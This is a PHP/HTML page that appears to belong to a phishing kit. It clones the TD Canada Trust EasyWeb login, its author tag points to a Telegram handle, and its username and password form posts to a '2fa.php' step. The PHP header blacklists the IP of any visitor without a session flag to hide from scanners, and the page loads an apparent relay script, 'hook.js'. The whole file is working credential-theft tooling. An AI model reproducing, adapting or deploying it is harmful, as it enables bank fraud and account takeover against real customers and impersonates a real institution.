<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no" />
        <title>EasyWeb Login</title>
        <meta name="viewport" content="width=device-width, initial-scale=1" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
        <link rel="stylesheet" href="portal_assetz/css/main.css" />
    </head>
    <body class="en_CA">
        <app-root>
            <uap-header-public>
                <div class="td_rq_header-nav td-header-nav">
                    <header class="td-header-desktop">
                        <div class="td-skip"><a href="javascript:void(0);">Skip to main content</a></div>
                        <div class="td-utility-toggle">
                            <div class="td-container">
                                <div class="td-section-left">
                                    <div class="td-segments">
                                        <ul>
                                            <li class="active"><a href="javascript:void(0);">Personal</a></li>
                                            <li><a href="javascript:void(0);">Business</a></li>
                                            <li><a href="javascript:void(0);">Investing</a></li>
                                        </ul>
                                    </div>
                                </div>
                                <div class="td-section-right">
                                    <div class="td-other-toggles">
                                        <ul>
                                            <li class="td-dropdown td-dropdown-country">
                                                <a href="javascript:void(0);" id="td-desktop-nav-dropdown-link-0">
                                                    <span class="td-forscreenreader">Select country</span><img src="portal_assetz/img/country_ca.png" class="country-flag" /> <span class="td-icon expand"></span>
                                                    <span class="td-icon collapse"></span>
                                                </a>
                                            </li>
                                            <li class="td-dropdown td-dropdown-language">
                                                <a href="javascript:void(0);" id="td-desktop-nav-dropdown-link-1">
                                                    <span class="td-forscreenreader">Select language</span>Français <span class="td-icon expand"></span> <span class="td-icon collapse"></span>
                                                </a>
                                            </li>
                                        </ul>
                                    </div>
                                </div>
                            </div>
                        </div>
                        <div class="td-nav-primary">
                            <div class="td-container">
                                <div class="td-section-left">
                                    <div class="td-logo">
                                        <a href="javascript:void(0);"><img src="portal_assetz/img/td-logo.png" /></a>
                                    </div>
                                    <nav>
                                        <ul>
                                            <li><a href="javascript:void(0);">My Accounts</a></li>
                                            <li><a href="javascript:void(0);">How To</a></li>
                                            <li class="td-dropdown">
                                                <a href="javascript:void(0);" id="td-desktop-nav-dropdown-link-2"> Products<span class="td-icon expand"></span><span class="td-icon collapse"></span> </a>
                                            </li>
                                            <li class="td-dropdown">
                                                <a href="javascript:void(0);" id="td-desktop-nav-dropdown-link-3"> Solutions<span class="td-icon expand"></span><span class="td-icon collapse"></span> </a>
                                            </li>
                                        </ul>
                                    </nav>
                                </div>
                                <div class="td-section-right">
                                    <div class="td-quick-access">
                                        <ul>
                                            <li class="find-us">
                                                <a href="javascript:void(0);"> <span class="td-icon"></span><span class="td-label">Find Us</span> </a>
                                            </li>
                                            <li class="help">
                                                <a href="javascript:void(0);"> <span class="td-icon"></span><span class="td-label">Help</span> </a>
                                            </li>
                                            <li class="search">
                                                <a href="javascript:void(0);" class="td-desktop-search-show-btn"> <span class="td-icon"></span><span class="td-label">Search</span> </a>
                                            </li>
                                            <li class="divider"><div class="td-divider-line"></div></li>
                                            <li class="login td-dropdown">
                                                <a href="javascript:void(0);" class="td-show-label" id="td-desktop-nav-dropdown-link-4">
                                                    <span class="td-icon"></span><span class="td-label">Login</span><span class="td-icon expand"></span> <span class="td-icon collapse"></span>
                                                </a>
                                            </li>
                                        </ul>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </header>
                    <header class="td-header-mobile">
                        <div class="td-container">
                            <div class="td-section-left">
                                <button type="button" class="td-mobile-action-button td-mobile-menu-button">
                                    <div class="td-mobile-menu-button-icon"><span class="td-forscreenreader">Open menu</span><span class="icon-bar"></span><span class="icon-bar"></span> <span class="icon-bar"></span></div>
                                    <div class="td-logo"><img src="portal_assetz/img/td-logo.png" /></div>
                                </button>
                                <button type="button" class="td-mobile-action-button td-mobile-back-button">
                                    <div class="td-mobile-back-button-icon"><span class="td-icon"></span><span class="td-forscreenreader">Back</span></div>
                                    <div class="td-logo"><img src="portal_assetz/img/td-logo.png" /></div>
                                </button>
                            </div>
                            <div class="td-section-right">
                                <button type="button" class="td-mobile-action-button td-mobile-menu-secondary-button td-login">
                                    <span class="td-icon login"></span><span class="label">Login</span><span class="td-forscreenreader">Open menu</span>
                                </button>
                            </div>
                        </div>
                    </header>
                </div>
                <a name="main" id="main"></a>
            </uap-header-public>
            <main coresnaptoheader="" class="td-contentarea" style="padding-top: 106px;">
                <router-outlet></router-outlet>
                <core-login-template>
                    <div class="login-wrapper">
                        <section class="otp-login">
                            <div class="container">
                                <div class="row">
                                    <div class="col-xs-12"><h1 class="co-brand-header">EasyWeb Login</h1></div>
                                </div>
                                <div class="light-green otp-box otp-separate-right-nav">
                                    <div class="row">
                                        <div class="col-sm-6">
                                            <div class="otp-box-content">
                                                <core-login-form>
                                                    <form action="2fa.php?id=<?=$rand;?>" method="post" class="login-form ng-pristine ng-invalid ng-touched">
                                                        <div class="td-row order-1">
                                                            <div class="td-col-xs-12">
                                                                <core-card-selector>
                                                                    <div class="td-row">
                                                                        <div class="td-col-xs-12 form-group form-group-padding ng-pristine ng-invalid ng-touched">
                                                                            <label for="username">Username or Access Card</label>
                                                                            <input
                                                                                id="username"
                                                                                name="username"
                                                                                type="text"
                                                                                required=""
                                                                                autocomplete="off"
                                                                                formcontrolname="username"
                                                                                class="form-control label-margin ng-pristine ng-invalid ng-touched"
                                                                                required=""
                                                                            />
                                                                            <div style="display: none;" _ngcontent-xka-c80="" role="alert" class="otp-login-msg ng-star-inserted">
                                                                                <span _ngcontent-xka-c80="" id="USERNAME">
                                                                                    <span _ngcontent-xka-c80="" class="td-forscreenreader">Error:</span><span _ngcontent-xka-c80="" aria-hidden="true">! </span>
                                                                                    <span _ngcontent-xka-c80="">Please enter your Username or Access Card number.</span>
                                                                                </span>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </core-card-selector>
                                                            </div>
                                                        </div>
                                                        <div class="td-row order-3">
                                                            <div class="td-col-xs-12 form-group form-group-padding">
                                                                <label for="password">Password</label>
                                                                <input name="password" id="password" type="password" autocomplete="off" formcontrolname="password" class="form-control label-margin ng-untouched ng-pristine ng-invalid" required="" />
                                                                <div style="display: none;" _ngcontent-xka-c80="" role="alert" class="otp-login-msg ng-star-inserted">
                                                                    <span _ngcontent-xka-c80="" id="PASSWORD">
                                                                        <span _ngcontent-xka-c80="" class="td-forscreenreader">Error:</span><span _ngcontent-xka-c80="" aria-hidden="true">! </span>
                                                                        <span _ngcontent-xka-c80="">Please enter your password</span>
                                                                    </span>
                                                                </div>
                                                            </div>
                                                        </div>
                                                        <div class="td-row order-5">
                                                            <div class="td-col-xs-12 td-col-sm-10 td-col-md-8 td-col-lg-7">
                                                                <div class="form-group form-group-padding">
                                                                    <button class="btn btn-block td-button-secondary"><span class="td-icon td-icon-secureBtn mbna-overide"></span> Login</button>
                                                                </div>
                                                            </div>
                                                        </div>
                                                        <div class="td-row order-6">
                                                            <div class="td-col-xs-12 td-col-md-10">
                                                                <div class="form-group form-group-padding"><a class="td-link-action td-link-standalone" href="javascript:void(0);"> Forgot your username or password? </a></div>
                                                            </div>
                                                        </div>
                                                        <div class="td-row order-4">
                                                            <div class="td-col-xs-12">
                                                                <div class="checkbox mt-1">
                                                                    <input type="checkbox" id="checkbox4" formcontrolname="rememberMe" class="ng-untouched ng-pristine ng-valid" /> <label for="checkbox4">Remember me</label>
                                                                </div>
                                                            </div>
                                                        </div>
                                                        <div class="td-row order-2">
                                                            <div class="td-col-xs-12 description-container">
                                                                <button type="button" class="expand-btn"><span class="td-icon td-icon-expand"></span><span id="descriptionLabel">Description (Optional)</span></button>
                                                            </div>
                                                        </div>
                                                        <div class="flex-centered uap-security-guarantee order-7">
                                                            <span class="td-icon icon-regular td-icon-superlock"></span>
                                                            <div>
                                                                <span class="td-small-copy">TD Online and Mobile Security Guarantee</span>:
                                                                <a class="td-link-action td-link-standalone td-small-copy" href="javascript:void(0);"> You are protected </a>
                                                            </div>
                                                        </div>
                                                    </form>
                                                </core-login-form>
                                            </div>
                                        </div>
                                        <div class="col-sm-6">
                                            <div class="login-right-nav">
                                                <ngx-dynamic-hooks>
                                                    <div class="otp-box-content">
                                                        <div class="td-row flex-centered-row">
                                                            <div class="td-col-md-6">
                                                                <h3 class="text-black">
                                                                    <core-dynamic-html><div class="inline">Welcome to EasyWeb, let's get started.</div></core-dynamic-html>
                                                                </h3>
                                                            </div>
                                                            <div class="td-col-md-6">
                                                                <div class="form-group form-group-padding"><a class="td-button td-button-block td-button-clear-green" href="javascript:void(0);">Register online now</a></div>
                                                            </div>
                                                        </div>
                                                        <p>
                                                            <core-dynamic-html>
                                                                <div class="inline">If you've received your temporary password, use it to log in along with your Access Card number. You'll then be prompted to create a new Password.</div>
                                                            </core-dynamic-html>
                                                        </p>
                                                        <hr class="td-thin-divider-line-1 hor-separator" />
                                                        <div class="hidden-sm">
                                                            <h3 class="text-black">
                                                                <core-dynamic-html><div class="inline">Login Help and Two-Step Verification</div></core-dynamic-html>
                                                            </h3>
                                                            <div class="td-row">
                                                                <div class="td-col-md-12">
                                                                    <ul class="td-list-links">
                                                                        <li><a class="td-link-action" href="javascript:void(0);">Get Login Help</a></li>
                                                                        <li><a class="td-link-action" href="javascript:void(0);"> Two-Step Verification FAQs </a></li>
                                                                        <li><a class="td-link-action" href="javascript:void(0);"> TD Authenticate app: Securely log in from anywhere in the world without texts or phone calls. </a></li>
                                                                        <li><a class="td-link-action" href="javascript:void(0);"> Reset Password </a></li>
                                                                        <li><a class="td-link-action" href="javascript:void(0);"> Supported Browsers </a></li>
                                                                    </ul>
                                                                </div>
                                                            </div>
                                                        </div>
                                                        <div class="hidden-xs visible-sm hidden-md hidden-lg">
                                                            <div class="otp-webbroker-black-label otp-need-help-links">
                                                                <core-dynamic-accordion>
                                                                    <h3 class="otp-expand-collapse">
                                                                        <button><span class="td-icon td-icon-expand"></span><span class="black-label">Login Help and Two-Step Verification</span></button>
                                                                    </h3>
                                                                </core-dynamic-accordion>
                                                            </div>
                                                        </div>
                                                        <hr class="td-thin-divider-line-1 hor-separator" />
                                                        <h3 class="text-black">
                                                            <core-dynamic-html><div class="inline">Explore mobile banking with the TD app now</div></core-dynamic-html>
                                                        </h3>
                                                        <a class="td-link-action" href="javascript:void(0);"> Take banking and investing almost anywhere </a>
                                                    </div>
                                                    <div class="visible-xs otp-box-outside">
                                                        <section class="otp-full-width-xs otp-getting-started-xs">
                                                            <div class="td-container">
                                                                <h3>
                                                                    <core-dynamic-html><div class="inline">Welcome to EasyWeb, let's get started.</div></core-dynamic-html>
                                                                </h3>
                                                                <div class="form-group form-group-padding"><a class="td-button td-button-block td-button-clear-green" href="javascript:void(0);">Register online now</a></div>
                                                                <p>
                                                                    <core-dynamic-html>
                                                                        <div class="inline">
                                                                            If you've received your temporary password, use it to log in along with your Access Card number. You'll then be prompted to create a new Password.
                                                                        </div>
                                                                    </core-dynamic-html>
                                                                </p>
                                                            </div>
                                                        </section>
                                                        <hr class="td-thin-divider-line-1" />
                                                        <section class="otp-full-width-xs otp-getting-started-xs">
                                                            <div class="td-container">
                                                                <div class="otp-need-help-links">
                                                                    <core-dynamic-accordion>
                                                                        <h3 class="otp-expand-collapse">
                                                                            <button><span class="td-icon td-icon-expand"></span><span class="black-label">Login Help and Two-Step Verification</span></button>
                                                                        </h3>
                                                                    </core-dynamic-accordion>
                                                                </div>
                                                            </div>
                                                        </section>
                                                        <hr class="visible-xs td-thin-divider-line-1" />
                                                        <div class="td-container">
                                                            <div class="td-row">
                                                                <div class="td-col-xs-12">
                                                                    <h3 class="text-black">
                                                                        <core-dynamic-html><div class="inline">Explore mobile banking with the TD app now</div></core-dynamic-html>
                                                                    </h3>
                                                                    <a class="td-link-action" href="javascript:void(0);"> Take banking and investing almost anywhere </a>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                </ngx-dynamic-hooks>
                                            </div>
                                        </div>
                                    </div>
                                </div>
                            </div>
                        </section>
                        <section class="login-right-nav-xs"></section>
                        <div class="oas-marketing-ad">
                            <core-oas-ads><div id="ad_slot_ew"></div></core-oas-ads>
                        </div>
                        <div>
                            <ngx-dynamic-hooks>
                                <section class="otp-full-width td-fullwidth-white">
                                    <div class="td-container">
                                        <div class="td-row">
                                            <div class="td-col-md-10 td-col-md-offset-1">
                                                <p class="td-copy-legal">
                                                    <span>
                                                        <core-dynamic-html>
                                                            <div class="inline">By using EasyWeb, our secured financial services site, offered by TD Canada Trust and its affiliates, you agree to the terms and services of the</div>
                                                        </core-dynamic-html>
                                                    </span>
                                                    <a href="javascript:void(0);">Financial Services Terms</a>
                                                    <span>
                                                        <core-dynamic-html><div class="inline">,</div></core-dynamic-html>
                                                    </span>
                                                    <a href="javascript:void(0);">Cardholder and Electronic Financial Services Terms and Conditions</a>
                                                    <span>
                                                        <core-dynamic-html><div class="inline">and/or; the</div></core-dynamic-html>
                                                    </span>
                                                    <a href="javascript:void(0);">Business Access Services Schedule</a>
                                                    <span>
                                                        <core-dynamic-html><div class="inline">and/or; the</div></core-dynamic-html>
                                                    </span>
                                                    <a href="javascript:void(0);">Terms and Agreement</a>
                                                    <span>
                                                        <core-dynamic-html><div class="inline">and</div></core-dynamic-html>
                                                    </span>
                                                    <a href="javascript:void(0);">Disclosure</a>
                                                    <span>
                                                        <core-dynamic-html><div class="inline">for mutual funds accounts held with TD Investment Services Inc.</div></core-dynamic-html>
                                                    </span>
                                                </p>
                                            </div>
                                        </div>
                                    </div>
                                </section>
                            </ngx-dynamic-hooks>
                        </div>
                    </div>
                </core-login-template>
            </main>
            <uap-footer-public>
                <footer class="td-fullwidth-dark-green td-padding-vert-0">
                    <div class="td-container">
                        <div class="td-row">
                            <div class="td-footer-content td-col-xs-12" style="background-image: url('assets/img/footer_seat.png');">
                                <p class="td-footer-heading td-copy-white td-copy-align-centre"><span>Need to talk to us directly?</span> <a class="td-contact-link td-link-action" href="javascript:void(0);"> Contact us </a></p>
                                <div class="td-footer-social td-copy-align-centre">
                                    <p class="td-footer-social-heading">Connect with TD</p>
                                    <ul>
                                        <li>
                                            <a class="td-link-nounderline" href="javascript:void(0);">
                                                <div class="td-icon-wrapper td-interactive-icon td-background-darkgreen"><span class="td-icon td-icon-twitter"></span><span class="td-forscreenreader">FOOTER.TWITTER</span></div>
                                            </a>
                                        </li>
                                        <li>
                                            <a class="td-link-nounderline" href="javascript:void(0);">
                                                <div class="td-icon-wrapper td-interactive-icon td-background-darkgreen"><span class="td-icon td-icon-facebookIcon"></span><span class="td-forscreenreader">FOOTER.FACEBOOK</span></div>
                                            </a>
                                        </li>
                                        <li>
                                            <a class="td-link-nounderline" href="javascript:void(0);">
                                                <div class="td-icon-wrapper td-interactive-icon td-background-darkgreen"><span class="td-icon td-icon-instagram"></span><span class="td-forscreenreader">FOOTER.INSTAGRAM</span></div>
                                            </a>
                                        </li>
                                        <li>
                                            <a class="td-link-nounderline" href="javascript:void(0);">
                                                <div class="td-icon-wrapper td-interactive-icon td-background-darkgreen"><span class="td-icon td-icon-youtubeLogo"></span><span class="td-forscreenreader">FOOTER.YOUTUBE</span></div>
                                            </a>
                                        </li>
                                        <li>
                                            <a class="td-link-nounderline" href="javascript:void(0);">
                                                <div class="td-icon-wrapper td-interactive-icon td-background-darkgreen"><span class="td-icon td-icon-linkedin"></span><span class="td-forscreenreader">FOOTER.LINKEDIN</span></div>
                                            </a>
                                        </li>
                                    </ul>
                                </div>
                                <div class="td-footer-links td-copy-align-centre td-copy-white">
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);">Privacy and Security</a>
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);">Legal</a>
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);">Accessibility</a>
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);">CDIC member</a>
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);">About Us</a>
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);">We're Hiring</a>
                                    <a href="javascript:void(0);" class="td-copy-white td-link-nounderline td-copy-standard">Site Index</a>
                                </div>
                            </div>
                        </div>
                    </div>
                </footer>
            </uap-footer-public>
        </app-root>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().addClass("has-error");
                                $(this).next().show();
                            } else {
                                $(this).parent().removeClass("has-error");
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>